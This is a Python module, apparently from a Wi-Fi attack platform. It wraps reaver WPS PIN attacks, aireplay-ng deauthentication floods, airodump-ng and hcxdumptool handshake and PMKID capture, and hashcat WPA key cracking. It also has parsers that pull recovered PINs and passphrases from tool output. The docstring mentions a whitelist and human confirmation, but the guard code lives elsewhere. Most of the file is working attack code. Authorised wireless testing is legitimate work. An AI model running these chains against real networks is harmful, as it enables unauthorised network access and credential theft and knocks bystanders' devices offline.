"""Attack chains — subprocess templates, guarded by scope + human confirm.

Nothing here runs an attack on its own. Callers must:
  1. pass Scope.check() (BSSID in whitelist), and
  2. have a human confirm the target before queueing.
Demo mode never starts a subprocess.

Chains (v0.2):
  - WPS: reaver Pixie-Dust (verified: PIN succeeded on own AP).
  - WPS -p (v0.4.11): reaver with a known 8-digit PIN retrieves
    the PSK (proven manually on asus3000 2026-11-24: M1-M7,
    'Pin cracked in 33 seconds'). PIN via masked dialog only;
    PIN/PSK never reach the log, audit, or tasks.db.
  - Handshake: airodump capture + aireplay deauth (broadcast or
    per-station) + handshake validation + hashcat.
    Hashcat: `hashcat -m 22000 <file>.hc22000 ~/sage.policy.txt -w 3`
    (no sudo; -m 22000 needs .hc22000, NOT .cap; rockyou already
    exhausted 2026-11-13 — NEVER re-run rockyou.)
  - PMKID (new in v0.2): hcxdumptool capture + hcxpcapngtool convert
    to .hc22000 + hashcat. Only if both tools are present.

Progress parsers are pure functions over tool output lines, so they
are unit-testable without hardware. Failure reasons map to a next
step; 'wordlist exhausted' never means 'try rockyou'.

v0.4.15 hopping (2026-11-29): airodump_hop_command() added for the
live scan only — no --channel, so airodump-ng hops all channels.
Attack chains (handshake / WPS / PMKID) still pin the target AP's
own channel and are unchanged.
"""
from __future__ import annotations

import codecs
import csv
import io
import os
import re
import select
import shutil
import signal
import subprocess
import time

# --- constants (verified on the user's Kali) ---------------------------
WORDLIST = os.path.expanduser("~/sage.policy.txt")
HASHCAT_CMD = ["hashcat", "-m", "22000"]  # + [hc22000, wordlist, "-w", "3"]
MONITOR_IFACE = "wlan1mon"
# PMKID capture interface (NOT the monitor interface): hcxdumptool
# enables monitor mode on the interface itself via ioctl() and its
# manpage warns explicitly — "do not run hcxdumptool on logical
# (NETLINK) interfaces (monx, wlanxmon)" / "may not work as expected
# on virtual NETLINK interfaces". The platform's physical attack
# card is wlan1 (see nic.auto_select_interfaces); the monitor
# interface wlan1mon is a virtual interface built on top of it.
# Passing wlan1mon here is the likely reason the in-platform PMKID
# chain never produced a capture. Callers must pass the attack
# interface explicitly; this default only guards direct calls.
PMKID_IFACE = "wlan1"
# No 8-minute rule on this platform (2026-11-20 13:53 correction):
# no per-task deadline, no auto-stop. Any subprocess timeout is
# passed in explicitly by the caller / user, never hardcoded to 480.
# Hashcat's verified run took 1m38s on sage.policy.txt; the 3-min
# window is a measured fact, not a platform deadline.

FAIL_NEXT_STEP = {
    "no_handshake": "未抓到握手：确认客户端在线且有流量，重新 deauth 后再抓一次",
    "wps_locked": "WPS 已锁定：改走握手 + hashcat，不要反复打 PIN",
    "signal_weak": "信号太弱（如 22-24dBm）：换位置靠近目标，不要盲跑",
    "wordlist_exhausted": "密码不在 sage.policy.txt：不要重跑 rockyou（已穷举 0/1），换目标或等新词表",
    "timeout": "子进程超时被手动停止：记录现场，下一轮再试",
    "out_of_scope": "越界拒绝：目标不在约定白名单，立即停止",
    "channel_fail": "换信道失败：不要在错信道上盲跑，先看 iw dev wlan1mon info 的 PASS/FAIL",
    "no_pmkid_tool": "PMKID 工具缺失：未装 hcxdumptool / hcxpcapngtool，改走握手链",
    "no_handshake_tool": "握手校验工具缺失：未装 aircrack-ng / tshark，跳过校验直接跑 hashcat",
}


# --- progress parsers (pure, testable) ---------------------------------
def parse_reaver_line(line: str) -> dict:
    """Reaver output: '[+] ... 42.5% complete', PIN attempts, WPS locked."""
    out: dict = {}
    m = re.search(r"(\d+(?:\.\d+)?)\s*%\s*complete", line)
    if m:
        out["progress"] = float(m.group(1))
    m = re.search(r"(\d+)\s*/\s*(\d+)\s+PIN", line)
    if m:
        out["pin_attempt"] = int(m.group(1))
    if "WPS transaction failed" in line or "WPS locked" in line or "0x02" in line:
        out["locked_hint"] = True
    m = re.search(r"WPS PIN:\s*'(\d+)'", line)
    if m:
        out["pin"] = m.group(1)
    m = re.search(r"WPA PSK:\s*'([^']+)'", line)
    if m:
        out["psk"] = m.group(1)
    return out


def validate_wps_pin(pin: str) -> bool:
    """Known-PIN format check for WPS -p (v0.4.11).

    Format only: exactly 8 digits. Raises ValueError otherwise
    (the GUI shows the message in the dialog; reaver itself
    validates the checksum, never re-implemented here).
    """
    if not isinstance(pin, str) or not re.fullmatch(r"\d{8}", pin):
        raise ValueError("WPS -p 需要 8 位数字 PIN")
    return True


def redact_reaver_line(line: str) -> str:
    """Mask PIN/PSK values in one reaver output line (v0.4.11).

    reaver prints the PIN in its `Trying pin "..."` line and the
    recovered credentials as `WPS PIN: '...'` / `WPA PSK: '...'`.
    The WPS -p runner feeds its log callback through this, so the
    scrolling GUI log never holds a PIN or PSK. The parser still
    sees the raw line (ChainRunner calls log_cb and parser
    separately), so PSK extraction is unaffected.
    """
    line = re.sub(r'(Trying pin\s*")[^"]*(")', r"\1********\2", line)
    line = re.sub(r"(WPS PIN:\s*')[^']*(')", r"\1********\2", line)
    line = re.sub(r"(WPA PSK:\s*')[^']*(')", r"\1********\2", line)
    return line


def parse_hashcat_line(line: str) -> dict:
    """Hashcat status lines: Status, Recovered, Progress, Speed, Time.

    Also extracts the recovered PSK from a cracked-hash line
    (`WPA*02*<hash-fields>:<password>`, the format hashcat prints
    for a cracked hash and `hashcat --show` prints from the
    potfile). Before this, no parser ever looked for that line, so
    a hashcat success reported only 'Recovered (1, 1)' and the PSK
    itself was lost — unlike the WPS paths, which store it in
    memory for the task-detail dialog. The hash part contains no
    ':', so the password is everything after the first ':' (a ':'
    inside the password itself is preserved).
    """
    out: dict = {}
    m = re.search(r"Status\.+:\s*(\w+)", line)
    if m:
        out["status"] = m.group(1)
    m = re.search(r"Recovered\.+:\s*(\d+)/(\d+)", line)
    if m:
        out["recovered"] = (int(m.group(1)), int(m.group(2)))
    m = re.search(r"Progress\.+:\s*(\d+)/(\d+)\s*\(([\d.]+)%\)", line)
    if m:
        out["progress"] = (int(m.group(1)), int(m.group(2)), float(m.group(3)))
    # Was `Speed\.#\d+\.?+:` — that allows at most one '.' before
    # the ':', but hashcat prints `Speed.#1.........:`, so speed
    # never parsed (always {}). `\.+` matches the real run of dots.
    m = re.search(r"Speed\.#\d+\.+:\s*([\d.]+)\s*(\S+)", line)
    if m:
        out["speed"] = f"{m.group(1)} {m.group(2)}"
    m = re.search(r"Time\.Estimated\.+:\s*(.+)", line)
    if m:
        out["eta"] = m.group(1).strip()
    m = re.search(r"Time\.Started\.+:\s*(.+)", line)
    if m:
        out["started"] = m.group(1).strip()
    if "Exhausted" in line:
        out["exhausted"] = True
    m = re.match(r"WPA\*\d{2}\*[^:]*:(.+)$", line.strip())
    if m and m.group(1):
        out["psk"] = m.group(1)
    return out


def parse_handshake_check(text: str) -> dict:
    """Parse handshake-validation output (aircrack-ng / tshark / cowpatty).

    Returns {'has_handshake': bool, 'count': int, 'tool': str}.
    aircrack-ng prints e.g. '1 handshake', tshark EAPOL lines count.
    Anything else is 'no handshake found' — never guess True.
    """
    m = re.search(r"(\d+)\s+handshake", text, re.IGNORECASE)
    if m:
        n = int(m.group(1))
        return {"has_handshake": n > 0, "count": n, "tool": "aircrack-ng"}
    eapol = len(re.findall(r"EAPOL|eapol|Key \(Message \d of 4\)", text))
    if eapol:
        return {"has_handshake": eapol >= 2, "count": eapol, "tool": "tshark"}
    if "No handshake" in text or "0 handshake" in text:
        return {"has_handshake": False, "count": 0, "tool": "aircrack-ng"}
    return {"has_handshake": False, "count": 0, "tool": "unknown"}


def validate_handshake_file(path: str) -> dict:
    """Validate a .cap/.hc22000 file if a checker tool exists.

    Returns {'checked': bool, 'has_handshake': bool|None,
             'tool': str, 'reason': str}.
    checked=False means '未校验，工具缺失' — the caller logs that
    and continues to hashcat only for .hc22000 files.
    """
    if not path or not os.path.exists(path):
        return {"checked": False, "has_handshake": None, "tool": "none",
                "reason": f"文件不存在：{path}"}
    if path.endswith(".hc22000"):
        # A .hc22000 file is only valid if it actually holds a
        # WPA* hash line. The old code returned has_handshake=True
        # for ANY existing .hc22000 — including a 0-byte file from
        # a failed hcxpcapngtool run — so the chain went on to run
        # hashcat on an empty file and reported the resulting
        # failure as 'hashcat 未破解', hiding the real cause.
        try:
            with open(path, "r", encoding="utf-8", errors="replace") as fh:
                for raw in fh:
                    if raw.strip().startswith("WPA*"):
                        return {"checked": True, "has_handshake": True,
                                "tool": "hc22000",
                                "reason": ".hc22000 文件含有效 WPA* 握手行"}
        except OSError as exc:
            return {"checked": False, "has_handshake": None, "tool": "hc22000",
                    "reason": f".hc22000 文件无法读取：{exc}"}
        return {"checked": True, "has_handshake": False, "tool": "hc22000",
                "reason": ".hc22000 文件无有效 WPA* 握手行（转换未产出握手）"}
    tool = None
    cmd: list[str] = []
    if shutil.which("aircrack-ng"):
        tool, cmd = "aircrack-ng", ["aircrack-ng", path]
    elif shutil.which("tshark"):
        tool, cmd = "tshark", ["tshark", "-r", path, "-Y", "eapol"]
    else:
        return {"checked": False, "has_handshake": None, "tool": "none",
                "reason": "未校验，工具缺失：未装 aircrack-ng / tshark"}
    try:
        out = subprocess.run(cmd, capture_output=True, text=True,
                             stdin=subprocess.DEVNULL, timeout=30)
        parsed = parse_handshake_check(out.stdout + out.stderr)
        parsed["checked"] = True
        parsed["reason"] = f"{tool} 校验完成"
        return parsed
    except (subprocess.TimeoutExpired, OSError) as exc:
        return {"checked": False, "has_handshake": None, "tool": tool,
                "reason": f"校验失败：{exc}"}


def parse_airodump_csv(text: str) -> tuple[list[dict], list[dict]]:
    """Parse airodump-ng -w CSV text. Returns (aps, stations)."""
    aps: list[dict] = []
    stations: list[dict] = []
    section = None
    reader = csv.reader(io.StringIO(text))
    for row in reader:
        if not row:
            continue
        head = row[0].strip()
        if head == "BSSID":
            section = "ap"
            continue
        if head == "Station MAC":
            section = "station"
            continue
        if section == "ap" and len(row) >= 14:
            aps.append({
                "bssid": row[0].strip().upper(), "first_seen": row[1].strip(),
                "last_seen": row[2].strip(), "channel": row[3].strip(),
                "privacy": row[5].strip(), "cipher": row[6].strip(),
                "auth": row[7].strip(), "power": row[8].strip(),
                "beacons": row[9].strip(), "data": row[10].strip(),
                "ssid": row[13].strip(),
            })
        elif section == "station" and len(row) >= 6:
            stations.append({
                "mac": row[0].strip().upper(), "first_seen": row[1].strip(),
                "last_seen": row[2].strip(), "power": row[3].strip(),
                "packets": row[4].strip(), "bssid": row[5].strip().upper(),
                "probed": row[6].strip() if len(row) > 6 else "",
            })
    return aps, stations


def _num(value, default: float = 0.0) -> float:
    try:
        return float(value)
    except (TypeError, ValueError):
        return default


def sort_devices(devices: list[dict], key: str, reverse: bool = False) -> list[dict]:
    """Sort device rows for the GUI (pure, testable). Keys: signal/packets/mac."""
    if key == "signal":
        return sorted(devices, key=lambda d: _num(d.get("power")), reverse=not reverse)
    if key == "packets":
        return sorted(devices, key=lambda d: _num(d.get("packets")), reverse=True)
    if key == "mac":
        return sorted(devices, key=lambda d: str(d.get("mac", "")), reverse=reverse)
    return list(devices)


def sort_aps(aps: list[dict], key: str, reverse: bool = False) -> list[dict]:
    """Sort AP rows (pure, testable). Keys: signal/channel/ssid."""
    if key == "signal":
        return sorted(aps, key=lambda a: _num(a.get("power")), reverse=not reverse)
    if key == "channel":
        return sorted(aps, key=lambda a: _num(a.get("channel")), reverse=reverse)
    return sorted(aps, key=lambda a: str(a.get("ssid", "")), reverse=reverse)


def classify_failure(reason_key: str) -> str:
    return FAIL_NEXT_STEP.get(reason_key, "未知失败：看日志原文，再决定下一步")


# --- subprocess runner ---------------------------------------------------
class ChainRunner:
    """Runs one chain command with a hard timeout; kill is one-click."""

    def __init__(self, log_cb=None, progress_cb=None):
        self.proc: subprocess.Popen | None = None
        self.log_cb = log_cb or (lambda line: None)
        self.progress_cb = progress_cb or (lambda parsed: None)

    def run(self, cmd: list[str], timeout_s: int,
            parser=None) -> dict:
        """Run cmd, stream lines to log_cb/parser, kill on timeout.
        Returns {'rc', 'timed_out', 'parsed': merged parser dicts}.

        v0.4.9: stdin is DEVNULL, never inherited. reaver 1.6.6
        prints '[?] Restore previous session? [n/Y]' and reads
        stdin — with the launch terminal inherited it blocked there
        forever (Kali 2026-11-24 09:15: 13+ min, 0 CPU, GUI log
        stuck at 'Switching wlan1mon to channel 6', and the user
        could not type into the launch terminal). DEVNULL gives it
        EOF at once, so it defaults to 'no restore' and proceeds;
        airodump/hashcat/hcx never read stdin, so the same treatment
        is harmless for them.

        v0.4.10: select-based read loop with a deadline. The old
        loop blocked in readline() between timeout checks, so a
        child that printed nothing starved the timeout entirely
        (sandbox: a silent 10 s child with timeout_s=2 returned
        after 10.0 s with timed_out=False — the 09:15 reaver was
        still alive past 09:30 for exactly this reason). It also
        span at ~100% CPU when a child closed stdout but kept
        running: readline() returned '' at once while poll()
        stayed None, so the loop iterated with no sleep (measured
        2.99 s CPU in a 3 s window). Now the loop waits on the fd
        with select, and after EOF it waits on the process instead
        of spinning. The old post-timeout blocking wait(timeout=5)
        on the live child is gone too — stop() kills it at once.
        The return code is captured before stop() (the old code
        always returned rc=None because finally ran first)."""
        self.proc = subprocess.Popen(
            cmd, stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            start_new_session=True)
        parsed: dict = {}
        timed_out = False
        rc = None
        assert self.proc.stdout is not None
        fd = self.proc.stdout.fileno()
        os.set_blocking(fd, False)
        decoder = codecs.getincrementaldecoder("utf-8")("replace")
        buf = ""
        deadline = time.monotonic() + timeout_s
        eof = False
        try:
            while True:
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    timed_out = True
                    break
                if eof:
                    if self.proc.poll() is not None:
                        break
                    try:
                        self.proc.wait(timeout=min(remaining, 0.1))
                    except subprocess.TimeoutExpired:
                        pass
                    continue
                try:
                    rlist, _, _ = select.select(
                        [fd], [], [], min(remaining, 0.25))
                except OSError:
                    continue
                if not rlist:
                    continue
                try:
                    chunk = os.read(fd, 65536)
                except BlockingIOError:
                    continue
                except OSError:
                    eof = True
                    continue
                if not chunk:
                    eof = True
                    continue
                buf += decoder.decode(chunk)
                # A child that floods without newlines must not grow
                # the partial-line buffer without bound either.
                if "\n" not in buf and len(buf) > 1_000_000:
                    line, buf = buf[:1_000_000], buf[1_000_000:]
                    self._emit_line(line, parser, parsed)
                    continue
                while "\n" in buf:
                    line, buf = buf.split("\n", 1)
                    self._emit_line(line, parser, parsed)
            if buf:
                self._emit_line(buf, parser, parsed)
            rc = self.proc.poll()
        finally:
            self.stop()
        return {"rc": rc, "timed_out": timed_out, "parsed": parsed}

    def _emit_line(self, line: str, parser, parsed: dict) -> None:
        """One complete output line to log_cb + parser.

        The read loop only splits lines; delivery lives here so the
        loop stays readable. The GUI bounds delivery (see
        _put_log_bounded) — a flooding child must not be able to
        grow the GUI log without limit through this callback.
        """
        line = line.rstrip("\r")
        self.log_cb(line)
        if parser:
            new = parser(line)
            if new:
                parsed.update(new)
                self.progress_cb(dict(parsed))

    def stop(self) -> None:
        if self.proc and self.proc.poll() is None:
            try:
                os.killpg(os.getpgid(self.proc.pid), signal.SIGTERM)
            except (ProcessLookupError, PermissionError):
                pass
            try:
                self.proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                try:
                    os.killpg(os.getpgid(self.proc.pid), signal.SIGKILL)
                except (ProcessLookupError, PermissionError):
                    pass
        self.proc = None


class ParallelRunner:
    """Bookkeeping for up to MAX_PARALLEL concurrent chains (v0.2).

    Each task gets its own ChainRunner; the GUI refuses a third
    concurrent attack. No subprocess is started here.
    """
    MAX_PARALLEL = 2

    def __init__(self):
        self.runners: dict[int, ChainRunner] = {}

    def can_start(self) -> bool:
        return len(self.runners) < self.MAX_PARALLEL

    def register(self, task_id: int, runner: ChainRunner) -> bool:
        if not self.can_start() and task_id not in self.runners:
            return False
        self.runners[task_id] = runner
        return True

    def unregister(self, task_id: int) -> None:
        self.runners.pop(task_id, None)

    def stop_all(self) -> None:
        for runner in list(self.runners.values()):
            runner.stop()
        self.runners.clear()

    def active_count(self) -> int:
        return len(self.runners)


# --- command templates (scope-checked by caller, never run blind) -------
def wps_command(bssid: str, channel: str, iface: str = MONITOR_IFACE) -> list[str]:
    return ["reaver", "-i", iface, "-b", bssid, "-c", str(channel),
            "-K", "1", "-vv"]


def wps_pin_command(bssid: str, channel: str, pin: str,
                    iface: str = MONITOR_IFACE) -> list[str]:
    """WPS -p: known PIN retrieves the PSK (v0.4.11).

    Proven manually on asus3000 2026-11-24: full M1-M7 exchange,
    'Pin cracked in 33 seconds', WPA PSK retrieved — while
    Pixie-Dust failed on the same AP 4 times. No -K 1, no Pixie.
    The PIN is never logged: callers must pass the command to the
    runner without printing it, and must redact reaver's output
    lines (see redact_reaver_line) before they reach the GUI log.
    """
    if not validate_wps_pin(pin):
        raise ValueError("WPS -p 需要 8 位数字 PIN")
    return ["reaver", "-i", iface, "-b", bssid, "-c", str(channel),
            "-p", pin, "-vv"]


def airodump_command(channel: str, prefix: str, iface: str = MONITOR_IFACE) -> list[str]:
    # Live scan only needs the CSV summary; keep it csv-only.
    return ["airodump-ng", "--channel", str(channel), "--ignore-negative-one",
            "--write", prefix, "--output-format", "csv", iface]


def airodump_hop_command(prefix: str, iface: str = MONITOR_IFACE) -> list[str]:
    """Live scan with full-channel hopping (v0.4.15).

    No --channel: airodump-ng hops all channels by default when no
    --channel is given. LIVE SCAN ONLY — attack chains
    (handshake_capture_command / wps_command / pmkid_capture_command)
    still pin the target AP's own channel, because an attack runs
    on the target's channel. Do not use this for any attack chain.
    """
    return ["airodump-ng", "--ignore-negative-one",
            "--write", prefix, "--output-format", "csv", iface]


def handshake_capture_command(channel: str, prefix: str,
                              iface: str = MONITOR_IFACE) -> list[str]:
    """airodump for the handshake chain (v0.4.7).

    MUST include pcap: --output-format csv writes only the .csv
    summary and no .cap, so a handshake capture built on
    airodump_command can never produce the -01.cap the chain reads.
    """
    return ["airodump-ng", "--channel", str(channel), "--ignore-negative-one",
            "--write", prefix, "--output-format", "pcap,csv", iface]


def deauth_command(bssid: str, iface: str = MONITOR_IFACE) -> list[str]:
    # Broadcast deauth; wlan1 must stay connected to tune the radio.
    return ["aireplay-ng", "--deauth", "5", "-a", bssid,
            "--ignore-negative-one", iface]


def deauth_station_command(bssid: str, station_mac: str,
                           iface: str = MONITOR_IFACE) -> list[str]:
    """Per-station deauth: -c <station> targets one client only."""
    if not station_mac:
        raise ValueError("按设备 deauth 需要选中设备的 MAC")
    return ["aireplay-ng", "--deauth", "5", "-a", bssid,
            "-c", station_mac.upper(), "--ignore-negative-one", iface]


def hashcat_command(hc22000_path: str, wordlist: str = WORDLIST) -> list[str]:
    if not hc22000_path.endswith(".hc22000"):
        raise ValueError("hashcat -m 22000 需要 .hc22000 文件，不是 .cap")
    return HASHCAT_CMD + [hc22000_path, wordlist, "-w", "3"]


def hashcat_show_command(hc22000_path: str) -> list[str]:
    """`hashcat --show`: re-print already-cracked `hash:password`
    pairs for this hash file from the potfile.

    Needed because a second run on an already-cracked hash shows
    Recovered 1/1 at once (potfile hit) without re-printing the
    cracked line in its live output — the live parser then sees
    'cracked' but no PSK. --show is the documented retrieval for
    that case. Its output contains the PSK, so callers must feed
    it through a discarding log callback, never the GUI log.
    """
    if not hc22000_path.endswith(".hc22000"):
        raise ValueError("hashcat --show 需要 .hc22000 文件，不是 .cap")
    return HASHCAT_CMD + [hc22000_path, "--show"]


def hcxpcapngtool_convert_command(input_path: str, hc22000_path: str) -> list[str]:
    """Shared .cap/.pcapng -> .hc22000 conversion (hcxpcapngtool).

    The handshake chain used to inline this command while the
    PMKID chain used pmkid_convert_command — two spellings of the
    same tool call. Both go through here now; pmkid_convert_command
    keeps its .pcapng-only guard on top.
    """
    if not input_path.endswith((".cap", ".pcap", ".pcapng")):
        raise ValueError("hcxpcapngtool 转换需要 .cap / .pcapng 文件")
    if not hc22000_path.endswith(".hc22000"):
        raise ValueError("转换输出需要 .hc22000 文件")
    return ["hcxpcapngtool", "-o", hc22000_path, input_path]


def pmkid_tools_present() -> tuple[bool, str]:
    """Check hcxdumptool + hcxpcapngtool (PMKID chain, v0.2)."""
    missing = [t for t in ("hcxdumptool", "hcxpcapngtool") if not shutil.which(t)]
    if missing:
        return False, "PMKID 工具缺失：" + "、".join(missing) + " 未装"
    return True, "hcxdumptool + hcxpcapngtool 可用"


def pmkid_capture_command(channel: str, prefix: str,
                          iface: str = PMKID_IFACE) -> list[str]:
    """hcxdumptool capture. iface is the PHYSICAL card (wlan1),
    not the virtual monitor interface — see PMKID_IFACE.

    7.x 写法（2026-12-01 真机教训）：hcxdumptool 7.1.2 不认
    v6 的 --enable_status=1（直接报 unrecognized option 退出，
    一个包都没抓）和 -o，改成 --rds=1 和 -w。"""
    return ["hcxdumptool", "-i", iface, "-c", str(channel),
            "--rds=1", "-w", prefix + ".pcapng"]


def pmkid_convert_command(pcapng_path: str, hc22000_path: str) -> list[str]:
    if not pcapng_path.endswith(".pcapng"):
        raise ValueError("PMKID 转换需要 .pcapng 文件")
    return hcxpcapngtool_convert_command(pcapng_path, hc22000_path)
